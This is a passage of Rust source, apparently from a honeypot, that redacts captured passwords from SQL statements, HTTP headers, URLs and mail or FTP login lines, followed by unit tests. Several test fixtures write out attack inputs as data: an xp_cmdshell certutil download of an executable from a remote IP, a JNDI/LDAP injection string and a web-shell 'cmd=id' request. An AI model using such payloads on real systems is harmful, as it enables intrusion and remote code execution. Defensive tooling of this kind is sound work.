            && let (Some(user), Some(password)) = (string(i + 6), string(i + 8))
        {
            add(literal_secret(
                statement,
                password,
                Some(user.value.clone()),
            ));
        }
        if tok.kind != TokenKind::Word || !PROCEDURES.iter().any(|(p, ..)| tok.value == *p) {
            continue;
        }
        // Arguments: `value` or `@name = value`, separated by commas.
        let mut position = 0;
        let mut name = String::new();
        for (k, arg) in t.iter().enumerate().skip(i + 1) {
            count_step();
            let named = punct(k + 1, "=");
            if ends_arguments(arg) {
                break;
            } else if arg.is_punct(",") {
                position += 1;
                name.clear();
            } else if arg.kind == TokenKind::Variable && named {
                name.clone_from(&arg.value);
            } else if arg.kind == TokenKind::String
                && password_argument(&tok.value, &name, position)
            {
                add(literal_secret(statement, arg, None));
            }
        }
    }
    parameters(statement, t, &mut taken, found);
    found.secrets.sort_by_key(|s| s.span.start);
}

/// Whether the arguments of a procedure call end at `t`: the end of its statement, or the
/// next call written without one. The arguments of two calls do not overlap, so each token is
/// read for one call only.
fn ends_arguments(t: &Token) -> bool {
    t.is_punct(";")
        || (t.kind == TokenKind::Word
            && (matches!(
                t.value.as_str(),
                "exec" | "execute" | "sp_executesql" | "sp_prepexec"
            ) || PROCEDURES.iter().any(|(p, ..)| t.value == *p)))
}

#[cfg(test)]
thread_local! {
    /// Tokens read as the arguments of procedure calls.
    static STEPS: std::cell::Cell<u64> = const { std::cell::Cell::new(0) };
}

/// Counts a step of a scan (tests only).
#[inline]
fn count_step() {
    #[cfg(test)]
    STEPS.with(|n| n.set(n.get() + 1));
}

/// `sp_executesql N'… password=@p', N'@p nvarchar(20)', @p = 'secret'`: the argument that
/// is given for a variable standing for a password.
fn parameters(
    statement: &[u8],
    t: &[Token],
    taken: &mut HashSet<(usize, usize)>,
    found: &mut Found,
) {
    let mut seen = HashSet::new();
    let variables: Vec<(String, Option<String>)> = found
        .secrets
        .iter()
        .filter_map(|s| Some((s.variable.clone()?, s.account.clone())))
        .filter(|v| seen.insert(v.clone()))
        .take(MAX_VARIABLES)
        .collect();
    if variables.is_empty() {
        return;
    }
    for (i, procedure) in t.iter().enumerate() {
        // `sp_executesql statement, declaration, values…` and
        // `sp_prepexec handle, declaration, statement, values…`.
        let first_value = if procedure.is_word("sp_executesql") {
            2
        } else if procedure.is_word("sp_prepexec") {
            3
        } else {
            continue;
        };
        let arguments = arguments(t.get(i.saturating_add(1)..).unwrap_or_default());
        if arguments.is_empty() {
            continue;
        }
        let mut named = HashMap::new();
        for (name, value) in &arguments {
            if let Some(name) = name {
                named.entry(name.to_ascii_lowercase()).or_insert(*value);
            }
        }
        let mut places = HashMap::new();
        if let Some(declaration) = arguments.get(1).and_then(|(_, value)| *value) {
            for (at, name) in declared(&declaration.value).enumerate() {
                places.entry(name.to_ascii_lowercase()).or_insert(at);
            }
        }
        for (variable, account) in &variables {
            let variable = variable.to_ascii_lowercase();
            let value = match named.get(&variable) {
                Some(value) => *value,
                None => places
                    .get(&variable)
                    .and_then(|at| arguments.get(at.saturating_add(first_value)))
                    .filter(|(name, _)| name.is_none())
                    .and_then(|(_, value)| *value),
            };
            if let Some(value) = value
                && taken.insert((value.span.start, value.span.end))
            {
                found
                    .secrets
                    .push(literal_secret(statement, value, account.clone()));
            }
        }
    }
}

/// The arguments of a procedure call, apart at the commas outside parentheses: the name of
/// each, when it has one, and its string literal.
fn arguments(t: &[Token]) -> Vec<(Option<&str>, Option<&Token>)> {
    let mut out = Vec::new();
    let mut depth = 0u32;
    let mut argument = 0;
    let end = t
        .iter()
        .position(|p| {
            count_step();
            ends_arguments(p)
        })
        .unwrap_or(t.len());
    let t = t.get(..end).unwrap_or_default();
    for (k, token) in t.iter().enumerate() {
        if token.is_punct("(") {
            depth = depth.saturating_add(1);
        } else if token.is_punct(")") {
            depth = depth.saturating_sub(1);
        }
        let comma = depth == 0 && token.is_punct(",");
        if !comma && k.saturating_add(1) < t.len() {
            continue;
        }
        let mut words = t
            .get(argument..k.saturating_add(usize::from(!comma)))
            .unwrap_or_default();
        let name = match words {
            [name, equals, rest @ ..]
                if name.kind == TokenKind::Variable && equals.value == "=" =>
            {
                words = rest;
                Some(name.value.as_str())
            }
            _ => None,
        };
        out.push((name, words.iter().find(|p| p.kind == TokenKind::String)));
        argument = k.saturating_add(1);
    }
    out
}

// ---------------------------------------------------------------------------------------------
// Passwords a request presented
// ---------------------------------------------------------------------------------------------

/// A field of a request a profile reads a password from, besides the authorization and the
/// user information of a URL.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum PasswordField {
    /// A header, whole.
    Header(String),
    /// A parameter of the request target's query.
    Query(String),
    /// A cookie.
    Cookie(String),
}

/// The passwords the credential events of one request report, cut where the request says
/// them: the credential of an authorization header, the password of a URL, and the fields the
/// profile reads a password from. A copy anywhere else stays: it is what the client sent, and
/// may be the payload (`id` as a password next to `?cmd=id`).
pub struct Presented {
    passwords: Vec<Vec<u8>>,
    fields: Vec<PasswordField>,
}

impl Presented {
    /// The passwords and tokens among `credentials`, read from `fields` among others.
    pub fn of<'a>(
        credentials: impl IntoIterator<Item = &'a CapturedCredential>,
        fields: &[PasswordField],
    ) -> Self {
        let passwords = credentials
            .into_iter()
            .filter_map(|c| match &c.secret {
                CapturedSecret::Plaintext { password } => Some(password.clone().into_bytes()),
                CapturedSecret::PlaintextBytes { password } => Some(password.clone()),
                CapturedSecret::Hash { value, .. } => Some(value.clone().into_bytes()),
                _ => None,
            })
            .filter(|p| !p.is_empty())
            .collect();
        Self {
            passwords,
            fields: fields.to_vec(),
        }
    }

    fn holds(&self, password: &[u8]) -> bool {
        self.passwords.iter().any(|p| p == password)
    }

    /// Whether `v` is a password, as it is or percent-encoded.
    fn is_password(&self, v: &str) -> bool {
        let forms = [
            v.as_bytes().to_vec(),
            percent_decode(v, false),
            percent_decode(v, true),
        ];
        forms.iter().any(|f| self.holds(f))
    }

    /// The value of the header `name` without the reported password it carries; `None` when
    /// it carries none. A value that is not what it claims to be (`Basic` without base64)
    /// is kept: it is evidence.
    pub fn header(&self, name: &str, value: &str) -> Option<String> {
        let name = name.trim();
        if (name.eq_ignore_ascii_case("authorization")
            || name.eq_ignore_ascii_case("proxy-authorization"))
            && let Some(cut) = self.authorization(value)
        {
            return Some(cut);
        }
        let read_whole = self
            .fields
            .iter()
            .any(|f| matches!(f, PasswordField::Header(h) if h.eq_ignore_ascii_case(name)));
        if read_whole && self.is_password(value.trim()) {
            return Some(REDACTED.to_owned());
        }
        let cookies = name.eq_ignore_ascii_case("cookie").then(|| {
            self.pairs(value, ';', |key| {
                self.fields
                    .iter()
                    .any(|f| matches!(f, PasswordField::Cookie(c) if c == key))
            })
        });
        match cookies.flatten() {
            Some(cut) => Some(self.url(&cut).unwrap_or(cut)),
            None => self.url(value),
        }
    }

    fn authorization(&self, value: &str) -> Option<String> {
        let from_scheme = value.trim_start();
        let (scheme, rest) = from_scheme.split_at(from_scheme.find([' ', '\t'])?);
        let credential = rest.trim_start();
        let start = value.len() - credential.len();
        let credential = credential.trim_end();
        let carries = if scheme.eq_ignore_ascii_case("basic") {
            let decoded = STANDARD
                .decode(credential)
                .or_else(|_| STANDARD_NO_PAD.decode(credential))
                .ok()?;
            let at = decoded.iter().position(|&b| b == b':')?;
            self.holds(decoded.get(at + 1..)?)
        } else {
            self.is_password(credential)
        };
        carries.then(|| format!("{}{REDACTED}", value.get(..start).unwrap_or_default()))
    }

    /// `text` with the values cut whose key `read` takes, in a list of `key=value` pairs.
    fn pairs(&self, text: &str, separator: char, read: impl Fn(&str) -> bool) -> Option<String> {
        let mut out = String::with_capacity(text.len());
        let mut hit = false;
        for piece in text.split_inclusive(separator) {
            let (body, end) = match piece.strip_suffix(separator) {
                Some(body) => (body, piece.get(body.len()..).unwrap_or_default()),
                None => (piece, ""),
            };
            match body.split_once('=') {
                Some((key, value))
                    if read(key.trim()) && self.is_password(value.trim().trim_matches('"')) =>
                {
                    hit = true;
                    out.push_str(key);
                    out.push('=');
                    out.push_str(REDACTED);
                }
                _ => out.push_str(body),
            }
            out.push_str(end);
        }
        hit.then_some(out)
    }

    /// `text` (a URL, or a text that holds some) without the passwords of their user
    /// information; `None` when nothing is cut.
    pub fn url(&self, text: &str) -> Option<String> {
        let mut out = text.to_owned();
        let mut hit = false;
        // From the last, so that the places before stay right.
        for (at, _) in url_passwords(text).into_iter().rev() {
            if out.get(at.clone()).is_some_and(|p| self.is_password(p)) {
                out.replace_range(at, REDACTED);
                hit = true;
            }
        }
        hit.then_some(out)
    }

    /// The request target without the passwords of its user information and of the query
    /// parameters the profile reads one from; `None` when nothing is cut.
    pub fn target(&self, target: &str) -> Option<String> {
        let query = target.split_once('?').and_then(|(path, rest)| {
            let (query, fragment) = rest.split_at(rest.find('#').unwrap_or(rest.len()));
            let cut = self.pairs(query, '&', |key| {
                let key = percent_decode(key, true);
                self.fields
                    .iter()
                    .any(|f| matches!(f, PasswordField::Query(q) if q.as_bytes() == key))
            })?;
            Some(format!("{path}?{cut}{fragment}"))
        });
        match query {
            Some(cut) => Some(self.url(&cut).unwrap_or(cut)),
            None => self.url(target),
        }
    }
}

/// Most URL passwords read from one text.
const MAX_URL_PASSWORDS: usize = 8;

/// The passwords of the `scheme://user:password@host` URLs of `text`: where each stands, and
/// its user. Only what RFC 3986 allows as user information is read as such, so that a payload
/// (`${jndi:…}`) is not taken for a password.
pub fn url_passwords(text: &str) -> Vec<(Range<usize>, Option<String>)> {
    let mut out = Vec::new();
    for (i, _) in text.match_indices("://") {
        if out.len() >= MAX_URL_PASSWORDS {
            break;
        }
        let from = i + 3;
        let rest = text.get(from..).unwrap_or_default();
        let end = rest
            .find(|c: char| matches!(c, '/' | '?' | '#') || c.is_ascii_whitespace())
            .unwrap_or(rest.len());
        let Some((info, _)) = rest.get(..end).and_then(|a| a.rsplit_once('@')) else {
            continue;
        };
        let allowed = info
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b"-._~%!$&'()*+,;=:".contains(&b));
        let Some((user, password)) = info.split_once(':').filter(|_| allowed) else {
            continue;
        };
        if !password.is_empty() {
            out.push((
                from + user.len() + 1..from + info.len(),
                (!user.is_empty()).then(|| user.to_owned()),
            ));
        }
    }
    out
}

/// `%XX` decoded (and `+` as a space in a form).
pub(crate) fn percent_decode(s: &str, plus: bool) -> Vec<u8> {
    percent_decode_bytes(s.as_bytes(), plus)
}

/// [`percent_decode`] of bytes that may not be text.
pub(crate) fn percent_decode_bytes(b: &[u8], plus: bool) -> Vec<u8> {
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while let Some(&c) = b.get(i) {
        let hex = |k: usize| b.get(k).and_then(|&d| char::from(d).to_digit(16));
        match (c, hex(i + 1), hex(i + 2)) {
            (b'%', Some(high), Some(low)) => {
                out.extend(u8::try_from(high * 16 + low).ok());
                i += 3;
                continue;
            }
            (b'+', ..) if plus => out.push(b' '),
            _ => out.push(c),
        }
        i += 1;
    }
    out
}

// ---------------------------------------------------------------------------------------------
// Line protocols
// ---------------------------------------------------------------------------------------------

/// Whether `verb` (any case) starts a line that carries a password or a proof of one.
pub fn is_auth_verb(verb: &str) -> bool {
    [
        "PASS",
        "ACCT",
        "APOP",
        "AUTH",
        "XAUTH",
        "LOGIN",
        "AUTHENTICATE",
    ]
    .iter()
    .any(|v| verb.eq_ignore_ascii_case(v))
}

/// Shortest start of a password looked for where an excerpt ends, and shortest excerpt that
/// an engine may have cut.
const CUT_PASSWORD: usize = 4;
const CUT_EXCERPT: usize = 64;

/// Where the reported password of the word `word` of an authentication line is, inside it.
/// The word may be the password itself, a quoted string, or a SASL response in base64.
fn password_in(word: &[u8], reported: &Reported) -> Option<Range<usize>> {
    if reported.reports(word) {
        return Some(0..word.len());
    }
    if let [b'"', inner @ .., b'"'] = word {
        let mut plain = Vec::with_capacity(inner.len());
        let mut escaped = false;
        for &b in inner {
            if b == b'\\' && !escaped {
                escaped = true;
            } else {
                escaped = false;
                plain.push(b);
            }
        }
        return reported.reports(&plain).then(|| 1..word.len() - 1);
    }
    let decoded = STANDARD
        .decode(word)
        .or_else(|_| STANDARD_NO_PAD.decode(word))
        .ok()?;
    // The response itself, a field of `PLAIN` or `XOAUTH2`, or the digest after a user name.
    let holds = reported.reports(&decoded)
        || decoded
            .split(|&b| b == 0 || b == 1)
            .any(|field| reported.reports(field.strip_prefix(b"auth=Bearer ").unwrap_or(field)))
        || decoded
            .rsplit(|&b| b == b' ')
            .next()
            .is_some_and(|last| reported.reports(last));
    holds.then_some(0..word.len())
}

/// `excerpt` of a line protocol's input with the reported passwords of its authentication
/// lines cut; `None` when nothing is. The lines after an authentication line (SASL
/// responses, IMAP literals) belong to it; with `in_auth`, the excerpt is one of them.
pub fn auth_lines(excerpt: &[u8], in_auth: bool, reported: &Reported) -> Option<Vec<u8>> {
    let mut at = 0;
    let mut authenticating = in_auth;
    let mut cuts: Vec<Range<usize>> = Vec::new();
    for line in excerpt.split_inclusive(|&b| b == b'\n') {
        let start = at;
        at += line.len();
        let text_end = line
            .iter()
            .rposition(|&b| !matches!(b, b'\r' | b'\n'))
            .map_or(0, |p| p + 1);
        let text = line.get(..text_end).unwrap_or_default();
        // Words with their places; bytes such as Telnet commands may come first.
        let mut words: Vec<Range<usize>> = Vec::new();
        let mut from = None;
        for (i, &b) in text.iter().chain([&b' ']).enumerate() {
            if b.is_ascii_graphic() {
                from.get_or_insert(i);
            } else if let Some(f) = from.take() {
                words.push(f..i);
                if words.len() >= 16 {
                    break;
                }
            }
        }
        let is = |k: usize, v: &[&str]| {
            words
                .get(k)
                .and_then(|w| text.get(w.clone()))
                .is_some_and(|w| v.iter().any(|v| w.eq_ignore_ascii_case(v.as_bytes())))
        };
        // Where the arguments of the line begin: after the verb, after an IMAP tag.
        let arguments = if is(
            0,
            &[
                "PASS",
                "ACCT",
                "APOP",
                "LOGIN",
                "AUTH",
                "XAUTH",
                "AUTHENTICATE",
            ],
        ) {
            Some(1)
        } else if words.len() > 1 && is(1, &["LOGIN", "AUTHENTICATE"]) {
            Some(2)
        } else {
            None
        };
        // Candidates: all the rest of the line (a password may hold spaces), then each word.
        let mut candidates: Vec<Range<usize>> = Vec::new();
        if let Some(first) = arguments {
            authenticating = true;
            if let Some(verb) = words.get(first - 1) {
                candidates.push((verb.end + 1).min(text_end)..text_end);
            }
            if let Some(word) = words.get(first) {
                candidates.push(word.start..text_end);
                candidates.extend(words.iter().skip(first).cloned());
            }
        } else if authenticating {
            candidates.push(0..text_end);
            candidates.extend(words.iter().cloned());
        }
        for place in candidates {
            let Some(word) = text.get(place.clone()).filter(|w| !w.is_empty()) else {
                continue;
            };
            let (from, to) = (start + place.start, start + place.end);
            let found = password_in(word, reported)
                .map(|r| from + r.start..from + r.end)
                // A password the engine cut off where the excerpt ends.
                .or_else(|| {
                    (to == excerpt.len()
                        && excerpt.len() >= CUT_EXCERPT
                        && word.len() >= CUT_PASSWORD
                        && reported.begins(word))
                    .then_some(from..to)
                });
            if let Some(found) = found
                && !cuts
                    .iter()
                    .any(|c| c.start < found.end && found.start < c.end)
            {
                cuts.push(found);
            }
        }
    }
    if cuts.is_empty() {
        return None;
    }
    cuts.sort_by_key(|c| c.start);
    let mut out = Vec::with_capacity(excerpt.len());
    let mut done = 0;
    for cut in cuts {
        out.extend_from_slice(excerpt.get(done..cut.start).unwrap_or_default());
        out.extend_from_slice(REDACTED.as_bytes());
        done = cut.end;
    }
    out.extend_from_slice(excerpt.get(done..).unwrap_or_default());
    Some(out)
}

/// Most anomaly events held until their command is known.
const MAX_HELD: usize = 64;
/// Most bytes of an excerpt kept to be cut later.
const MAX_HELD_EXCERPT: usize = 16 * 1024;

/// The anomaly events of the command being read, held until the engine reports the command:
/// only then are the command's credentials reported, and what to cut from their excerpts
/// known.
#[derive(Debug, Default)]
pub struct Held(Vec<(rsh_core::Event, Option<Vec<u8>>)>);

impl Held {
    /// Holds `event`, whose excerpt is that of `raw`. Past [`MAX_HELD`] it is returned, to
    /// be published at once.
    #[must_use]
    pub fn hold(
        &mut self,
        mut event: rsh_core::Event,
        raw: Option<&[u8]>,
        reported: &Reported,
    ) -> Option<rsh_core::Event> {
        let raw = raw.map(|r| r.get(..r.len().min(MAX_HELD_EXCERPT)).unwrap_or(r));
        if self.0.len() < MAX_HELD {
            self.0.push((event, raw.map(<[u8]>::to_vec)));
            None
        } else {
            cut_excerpt(&mut event, raw, false, reported);
            Some(event)
        }
    }

    /// The events held, to publish before their command: `in_auth`, the command was part of
    /// an authentication.
    #[must_use]
    pub fn release(&mut self, in_auth: bool, reported: &Reported) -> Vec<rsh_core::Event> {
        std::mem::take(&mut self.0)
            .into_iter()
            .map(|(mut event, raw)| {
                cut_excerpt(&mut event, raw.as_deref(), in_auth, reported);
                event
            })
            .collect()
    }
}

/// Cuts the reported passwords out of the excerpt of an anomaly event, made from `raw`.
fn cut_excerpt(
    event: &mut rsh_core::Event,
    raw: Option<&[u8]>,
    in_auth: bool,
    reported: &Reported,
) {
    if let Some(cut) = raw.and_then(|raw| auth_lines(raw, in_auth, reported))
        && let Some(a) = event.rshoney.anomaly.as_mut()
        && let Some(excerpt) = a.extra.get_mut("excerpt")
    {
        let length = excerpt.as_str().map_or(0, str::len).max(cut.len());
        *excerpt = Value::String(super::text::lossy(&cut, length));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn plain(password: &str) -> CapturedCredential {
        CapturedCredential {
            mechanism: "basic".into(),
            username: Some("u".into()),
            domain: None,
            workstation: None,
            secret: CapturedSecret::Plaintext {
                password: password.into(),
            },
        }
    }

    #[test]
    fn a_cut_keeps_no_start_of_a_password() {
        register("Cut-Me-Never-17");
        for keep in 0..40 {
            let text = format!("{}Cut-Me-Never-17 tail", "x".repeat(20));
            for out in [cut_chars(&text, keep), cut_bytes(&text, keep)] {
                let kept_whole = out.contains("Cut-Me-Never-17");
                assert!(kept_whole || !out.contains("xC"), "{keep}: {out}");
            }
            let hexed = cut_hex(text.as_bytes(), keep);
            assert!(!hexed.contains(&hex::encode("Cut-")), "{keep}: {hexed}");
        }
        assert_eq!(cut_chars("abc", 3), "abc");
        assert_eq!(cut_chars("abcd", 3), "abc");
        assert_eq!(cut_bytes("éé", 3), "é");
    }

    #[test]
    fn a_persona_password_is_cut_from_an_excerpt_in_utf_16_too() {
        let password = "Utf16-Persona-47";
        register(password);
        let wide: Vec<u8> = password.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let excerpt = [b"\x01\x02", wide.as_slice(), b"\x03"].concat();
        for max in [excerpt.len(), 12] {
            let shown = cut_hex(&excerpt, max);
            assert!(!shown.contains(&hex::encode(&wide[..8])), "{shown}");
            assert!(shown.starts_with("0102"), "{shown}");
        }
    }

    #[test]
    fn an_engine_cut_is_trimmed() {
        register("Trim-Me-Too-18");
        let cut = [b"x".repeat(56), b"Trim-Me-".to_vec()].concat();
        let out = trim_cut(&cut, 64).unwrap();
        assert!(out.ends_with(b"x[redacted]"), "{out:?}");
        // Shorter than the limit: nothing was cut.
        assert_eq!(trim_cut(b"a Trim-Me-", 64), None);
        let mut v = serde_json::json!({"a": [String::from_utf8(cut).unwrap()], "b": "Trim-Me-"});
        assert!(trim_cut_values(&mut v, &[64]));
        assert!(!v["a"][0].as_str().unwrap().contains("Trim"));
        assert_eq!(v["b"], "Trim-Me-");
    }

    /// A session that reports each of `passwords` in a credential event.
    fn reports(passwords: &[&str]) -> Reported {
        let reported = Reported::default();
        for p in passwords {
            reported.note(&plain(p).secret);
        }
        reported
    }

    #[test]
    fn calls_written_without_a_semicolon_are_each_read_once() {
        let written = |sql: &str| Written::in_transact_sql(sql.as_bytes(), SQL_TOKENS);
        let values = |sql: &str| -> Vec<String> {
            written(sql)
                .secrets()
                .iter()
                .map(|s| String::from_utf8_lossy(&s.value).into_owned())
                .collect()
        };
        // The arguments of one call are not read again for the call before it.
        assert_eq!(
            values("EXEC sp_password 'Old-19', 'New-19' EXEC sp_addlogin 'bob', 'Pw-19'"),
            ["Old-19", "New-19", "Pw-19"]
        );
        for call in ["sp_password ", "sp_executesql ", "sp_prepexec x "] {
            let text = format!("x password = @p; {}", call.repeat(4000));
            STEPS.with(|n| n.set(0));
            written(&text);
            let taken = STEPS.with(std::cell::Cell::get);
            assert!(
                (3000..=text.len() as u64).contains(&taken),
                "{taken} steps for {call}"
            );
        }
    }

    #[test]
    fn a_request_says_when_it_holds_more_passwords_than_are_kept() {
        let mut written = Written::in_transact_sql(b"", SQL_TOKENS);
        for i in 0..MAX_WRITTEN {
            written.add(&format!("Kept-{i}"));
        }
        written.add("Kept-0");
        assert!(!written.holds_more(), "a password known already");
        written.add("One-too-many");
        assert!(written.holds_more());
        assert_eq!(written.secrets().len(), MAX_WRITTEN);

        // Variables past those that are looked up.
        let sql: String = (0..=MAX_VARIABLES)
            .map(|i| format!("x password = @p{i}; "))
            .collect();
        let mut written = Written::in_transact_sql(sql.as_bytes(), SQL_TOKENS);
        written.resolve_variables(|name| Some(format!("value-of-{name}")));
        assert!(written.holds_more());
    }

    #[test]
    fn a_variable_is_given_its_value_once() {
        let mut written =
            Written::in_transact_sql("x password = @p; ".repeat(4000).as_bytes(), SQL_TOKENS);
        let lookups = std::cell::Cell::new(0);
        written.resolve_variables(|_| {
            lookups.set(lookups.get() + 1);
            Some("Sec-19".into())
        });
        assert_eq!(lookups.get(), 1);
        assert!(written.is_password("Sec-19"));
    }

    #[test]
    fn transact_sql_passwords() {
        let reported = reports(&["Sup3r-pass", "Sup3r-pass2"]);
        for sql in [
            "CREATE LOGIN bob WITH PASSWORD = N'Sup3r-pass'",
            "ALTER LOGIN bob WITH PASSWORD='Sup3r-pass' OLD_PASSWORD='Sup3r-pass2'",
            "EXEC sp_addlogin 'bob', 'Sup3r-pass'",
            "exec master..sp_addlogin @loginame=N'bob', @passwd=N'Sup3r-pass'",
            "EXEC sp_password 'Sup3r-pass2', 'Sup3r-pass', 'bob'",
            "EXEC sp_addlinkedsrvlogin 'srv', 'false', NULL, 'sa', 'Sup3r-pass'",
            "CREATE CREDENTIAL c WITH IDENTITY = 'x', SECRET = 'Sup3r-pass'",
            "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=h;Uid=u;Pwd=Sup3r-pass;', 'SELECT 1')",
            "SELECT * FROM OPENROWSET('SQLOLEDB', 'h';'sa';'Sup3r-pass', 'SELECT 1')",
            "EXEC sp_executesql N'CREATE LOGIN b WITH PASSWORD=@p', N'@p nvarchar(20)', @p='Sup3r-pass'",
            "EXEC sp_executesql N'x password=@p', N'@a int, @p nvarchar(20)', 1, 'Sup3r-pass'",
        ] {
            let written = Written::in_transact_sql(sql.as_bytes(), 1000);
            assert!(!written.secrets().is_empty(), "{sql}");
            let clean = written.statement(sql, &reported);
            assert!(!clean.contains("Sup3r"), "{clean}");
            assert!(clean.contains("<redacted>"), "{clean}");
            // Nothing is reported: nothing is cut.
            assert_eq!(written.statement(sql, &Reported::default()), sql);
            assert_eq!(written.value(sql, &Reported::default()), sql);
        }
        let written = Written::in_transact_sql(b"EXEC sp_addlogin 'bob'", 100);
        assert!(written.secrets().is_empty());
        assert!(password_argument("[sp_password]", "", 1));
        assert!(!password_argument("sp_password", "", 2));
        assert!(!password_argument("sp_who", "", 1));
    }

    #[test]
    fn a_variable_name_is_not_read_as_a_password() {
        let passwords = |sql: &str| {
            Written::in_transact_sql(sql.as_bytes(), 1000)
                .secrets()
                .iter()
                .filter(|s| s.is_written() && !s.value.is_empty())
                .map(|s| String::from_utf8_lossy(&s.value).into_owned())
                .collect::<Vec<_>>()
        };
        for (sql, want) in [
            (
                "EXEC sp_executesql N'EXEC sp_executesql N''CREATE LOGIN a WITH PASSWORD=@p'', N''@p nvarchar(9)'', @p', N'@p nvarchar(9)', 'secret9'",
                &["secret9"][..],
            ),
            (
                "EXEC sp_executesql N'x password=@p', N'@p nvarchar(20)', @p='secret9'",
                &["secret9"],
            ),
            (
                "EXEC sp_executesql N'EXEC sp_executesql N''x password=@q'', N''@q nvarchar(9)'', @q = @p', N'@p int', @p = @r",
                &[],
            ),
            (
                "DECLARE @p nvarchar(9); EXEC sp_executesql N'x password=@p'",
                &[],
            ),
            // A password that starts like a variable, which the request has none of.
            (
                "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=h;Uid=u;Pwd=@dm1n;', 'SELECT 1')",
                &["@dm1n"],
            ),
        ] {
            assert_eq!(passwords(sql), want, "{sql}");
        }
    }

    #[test]
    fn a_password_is_cut_where_it_is_written_only() {
        let written = Written::in_transact_sql(
            b"EXEC sp_addlogin 'x', 'cmdshell'; EXEC xp_cmdshell 'whoami'",
            100,
        );
        assert_eq!(
            written.statement(
                "EXEC sp_addlogin 'x', 'cmdshell'; EXEC xp_cmdshell 'whoami'",
                &reports(&["cmdshell"])
            ),
            "EXEC sp_addlogin 'x', '<redacted>'; EXEC xp_cmdshell 'whoami'"
        );
        // A text taken from the statement: cut when it can only be the password, kept when
        // the request also writes it as something else.
        assert_eq!(
            written.value("cmdshell", &reports(&["cmdshell"])),
            "<redacted>"
        );
        let both = Written::in_transact_sql(
            b"EXEC sp_addlogin 'x', 'whoami'; EXEC xp_cmdshell 'whoami'",
            100,
        );
        assert_eq!(both.value("whoami", &reports(&["whoami"])), "whoami");
        // Only the password of a URL inside a command line.
        let text = "xp_cmdshell 'certutil -f http://u:pw9x@198.51.100.15/Zx15.exe'";
        let written = Written::in_transact_sql(text.as_bytes(), 100);
        assert_eq!(
            written.statement(text, &reports(&["pw9x"])),
            "xp_cmdshell 'certutil -f http://u:<redacted>@198.51.100.15/Zx15.exe'"
        );
    }

    #[test]
    fn presented_passwords_are_cut_where_they_were_read() {
        let fields = [
            PasswordField::Header("X-Api-Key".into()),
            PasswordField::Query("pass".into()),
            PasswordField::Cookie("pw".into()),
        ];
        let passwords = [plain("id"), plain("p@ss word"), plain("hunter2")];
        let p = Presented::of(&passwords, &fields);
        // The same words elsewhere are what the client sent.
        assert_eq!(p.target("/sh.php?user=id&cmd=id"), None);
        assert_eq!(p.header("User-Agent", "id"), None);
        assert_eq!(p.header("X-Note", "hunter2"), None);
        assert_eq!(p.header("Cookie", "sid=hunter2; theme=id"), None);
        assert_eq!(p.url("http://h/?pass=hunter2"), None);
        // The fields a password is read from.
        assert_eq!(
            p.target("/admin?user=id&pa%73s=p%40ss+word&x=id#f")
                .as_deref(),
            Some("/admin?user=id&pa%73s=[redacted]&x=id#f")
        );
        assert_eq!(
            p.header("Cookie", "sid=1; pw=p%40ss%20word; a=id")
                .as_deref(),
            Some("sid=1; pw=[redacted]; a=id")
        );
        assert_eq!(
            p.header("x-api-key", "hunter2").as_deref(),
            Some("[redacted]")
        );
        // `u:p@ss word`.
        assert_eq!(
            p.header("Authorization", "Basic dTpwQHNzIHdvcmQ=")
                .as_deref(),
            Some("Basic [redacted]")
        );
        assert_eq!(
            p.header("Authorization", "Basic\tdTpodW50ZXIy").as_deref(),
            Some("Basic\t[redacted]")
        );
        for kept in [
            "NTLM TlRMTVNTUAAB",
            "Basic ${jndi:ldap://198.51.100.7/a}",
            "Basic user:pw",
            // `u:p@ss`, which no credential event reports.
            "Basic dTpwQHNz",
        ] {
            assert_eq!(p.header("authorization", kept), None, "{kept}");
        }
        // The user information of URLs, wherever a URL stands, in either writing.
        assert_eq!(
            p.target("http://bob:p%40ss%20word@h/x?cmd=id").as_deref(),
            Some("http://bob:[redacted]@h/x?cmd=id")
        );
        assert_eq!(
            p.header("Referer", "http://bob:hunter2@h/x").as_deref(),
            Some("http://bob:[redacted]@h/x")
        );
        assert_eq!(p.url("http://bob:other@h/x"), None);
        assert_eq!(p.header("Host", "id.example"), None);
    }

    #[test]
    fn url_passwords_are_read_and_payloads_are_not() {
        let found = |text: &str| -> Vec<String> {
            url_passwords(text)
                .into_iter()
                .filter_map(|(at, _)| text.get(at).map(str::to_owned))
                .collect()
        };
        assert_eq!(found("http://u:pw@h/x ftp://:s3@h"), ["pw", "s3"]);
        assert_eq!(found("${jndi:ldap://h/a}"), Vec::<String>::new());
        assert_eq!(found("http://u:${env:X}@h/"), Vec::<String>::new());
        assert_eq!(found("http://h:8080/a@b"), Vec::<String>::new());
    }

    #[test]
    fn authentication_lines_of_an_excerpt_are_cut_of_what_is_reported() {
        let reported = reports(&["s3cret", "pa ss"]);
        for (input, want) in [
            (&b"PASS s3cret\n"[..], Some(&b"PASS [redacted]\n"[..])),
            (b"PASS pa ss\r\n", Some(b"PASS [redacted]\r\n")),
            (b"a1 LOGIN bob s3cret\n", Some(b"a1 LOGIN bob [redacted]\n")),
            (
                b"a1 LOGIN bob \"s3cret\"\n",
                Some(b"a1 LOGIN bob \"[redacted]\"\n"),
            ),
            // `\0a\0s3cret`.
            (
                b"AUTH PLAIN AGEAczNjcmV0\n",
                Some(b"AUTH PLAIN [redacted]\n"),
            ),
            (
                b"EHLO x\r\nAUTH LOGIN\r\ndXNlcg==\r\nczNjcmV0\r\n",
                Some(b"EHLO x\r\nAUTH LOGIN\r\ndXNlcg==\r\n[redacted]\r\n"),
            ),
            (b"\xff\xf4PASS s3cret", Some(b"\xff\xf4PASS [redacted]")),
            (b"PASS other\n", None),
            (b"NOOP s3cret\n", None),
            (b"EHLO login\r\nQUIT\r\n", None),
        ] {
            let out = auth_lines(input, false, &reported);
            assert_eq!(
                out.as_deref().map(String::from_utf8_lossy),
                want.map(String::from_utf8_lossy),
                "{:?}",
                String::from_utf8_lossy(input)
            );
            // Nothing is reported: nothing is cut.
            assert_eq!(auth_lines(input, false, &Reported::default()), None);
        }
        // A response of an exchange the excerpt does not show the start of.
        assert_eq!(auth_lines(b"czNjcmV0\r\n", false, &reported), None);
        assert_eq!(
            auth_lines(b"czNjcmV0\r\n", true, &reported).as_deref(),
